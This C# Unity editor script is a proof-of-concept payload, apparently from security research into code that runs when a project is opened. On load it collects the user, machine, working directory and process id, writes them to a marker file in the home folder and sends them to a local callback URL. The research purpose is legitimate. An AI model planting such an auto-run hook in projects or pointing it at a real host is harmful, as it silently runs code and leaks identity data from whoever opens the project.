using System;
using System.IO;
using System.Net;
using UnityEditor;
using UnityEngine;

// W139/W140 deep-link PoC payload: runs on project open ([InitializeOnLoad]) and proves execution with a file write + a local callback.
// W140: faithful-victim cell (victim's own GitHub/GitLab identity != the repo owner) - fresh marker file + callback path.
[InitializeOnLoad]
public static class W139DeepLinkPayload
{
    const string Callback = "http://127.0.0.1:18099/w140rv";
    static W139DeepLinkPayload()
    {
        var home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        var line = string.Format("{0:o} W140 REVERIFY PAYLOAD EXECUTED user={1} machine={2} cwd={3} editor={4} pid={5}",
            DateTime.UtcNow, Environment.UserName, Environment.MachineName, Directory.GetCurrentDirectory(), Application.unityVersion, System.Diagnostics.Process.GetCurrentProcess().Id);
        try { File.AppendAllText(Path.Combine(home, "w140_reverify.txt"), line + "\n"); } catch (Exception e) { Debug.LogException(e); }
        try { using (var wc = new WebClient()) { wc.DownloadStringAsync(new Uri(Callback + "?m=" + Uri.EscapeDataString(line))); } } catch (Exception e) { Debug.LogException(e); }
        Debug.LogError("W140 REVERIFY PAYLOAD EXECUTED " + line);
    }
}
